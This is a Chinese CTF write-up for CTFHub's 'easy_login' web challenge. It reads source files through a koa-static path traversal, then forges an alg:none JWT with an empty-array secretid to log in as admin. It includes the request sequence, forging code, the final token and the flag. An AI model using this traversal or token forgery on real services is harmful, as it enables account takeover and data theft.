---
layout: null
---

### 题目名称：easy_login

题目来源：CTFHub（原题：2020-数字中国创新大赛虎符网络安全赛道-Web-easy_login）

题目类别：Web

题目描述：

![easy_login 登录页](Ch-ph-wp36-1.jpg)

### 解题思路

登录页引了 /static/js/app.js，文件开头有一段注释，说 koa-static 处理静态文件时路径没配好，直接填了根目录。这意味着 /static/ 是映射到程序根目录的，加 ../ 就能读到源码。

顺着读下去：app.js 里 require('./controller')，controller.js 里写死了 controllers 目录名，最后在 controllers/api.js 拿到全部接口逻辑。

接口里有三件事。注册时 username === 'admin' 会被拦。登录时 secretid 从 token 明文里取，用 global.secrets[sid] 拿密钥，再用 jwt.verify 验签。拿 flag 要求 ctx.session.username === 'admin'。

问题出在 secretid 上：它从 token 的 payload 里直接取，没验签就用了。传空数组 [] 时，[] < length 和 [] >= 0 都成立，但 global.secrets[[]] 等于 secrets[""]，是个 undefined。jwt.verify 拿到 undefined 密钥，再配上 alg: none，签名校验就整个失效了。

所以自己拼一个 alg: none、secretid: []、username: admin 的 token，签名段留空，请求 /api/login 就能把 session 里的用户名写成 admin。

### 详细步骤

1. 注册一个账号，不能是 admin，作用只是让 global.secrets 非空

    ```
    POST /api/register
    {"username":"u1","password":"p"}
    ```

2. 读源码，确认 koa-static 的根目录

    ```
    /static/../app.js
    /static/../package.json
    /static/../rest.js
    /static/../controller.js
    /static/../controllers/api.js
    ```

3. controllers/api.js 里的关键三段

    ```js
    'POST /api/register': async (ctx, next) => {
        if(!username || username === 'admin'){ throw new APIError('register error', 'wrong username'); }
        const secret = crypto.randomBytes(18).toString('hex');
        const secretid = global.secrets.length;
        global.secrets.push(secret)
        const token = jwt.sign({secretid, username, password}, secret, {algorithm: 'HS256'});
    },

    'POST /api/login': async (ctx, next) => {
        const sid = JSON.parse(Buffer.from(token.split('.')[1], 'base64').toString()).secretid;
        if(sid === undefined || sid === null || !(sid < global.secrets.length && sid >= 0)) { throw ... }
        const secret = global.secrets[sid];
        const user = jwt.verify(token, secret, {algorithm: 'HS256'});
        const status = username === user.username && password === user.password;
        if(status) { ctx.session.username = username; }
    },

    'GET /api/flag': async (ctx, next) => {
        if(ctx.session.username !== 'admin'){ throw new APIError('permission error', 'permission denied'); }
        const flag = fs.readFileSync('/flag').toString();
    }
    ```

4. 构造伪造 token，header 的 alg 写 none，payload 的 secretid 写空数组，签名留空

    ```js
    const b64 = s => btoa(s).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
    const h = b64(JSON.stringify({alg:"none",typ:"JWT"}));
    const p = b64(JSON.stringify({secretid:[],username:"admin",password:"p"}));
    const t = h + "." + p + ".";
    ```

    ![伪造 token](Ch-ph-wp36-2.jpg)

    得到：

    ```
    eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzZWNyZXRpZCI6W10sInVzZXJuYW1lIjoiYWRtaW4iLCJwYXNzd29yZCI6InAifQ.
    ```

5. 用这个 token 登录

    ```
    POST /api/login
    {"username":"admin","password":"p","authorization":"<上面那串>"}
    ```

    ![status=true](Ch-ph-wp36-3.jpg)

    返回 {"status":true}，同时下发 sses:aok 和 sses:aok.sig 两个 cookie

6. 带着 session 请求 flag

    ```
    GET /api/flag
    ```

    ![拿到 flag](Ch-ph-wp36-4.jpg)

    返回 ctfhub{0debfa79ab1fd3395c631ee6}，获得flag

### Payload

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzZWNyZXRpZCI6W10sInVzZXJuYW1lIjoiYWRtaW4iLCJwYXNzd29yZCI6InAifQ.
```

### flag

ctfhub{0debfa79ab1fd3395c631ee6}

### 总结&反思
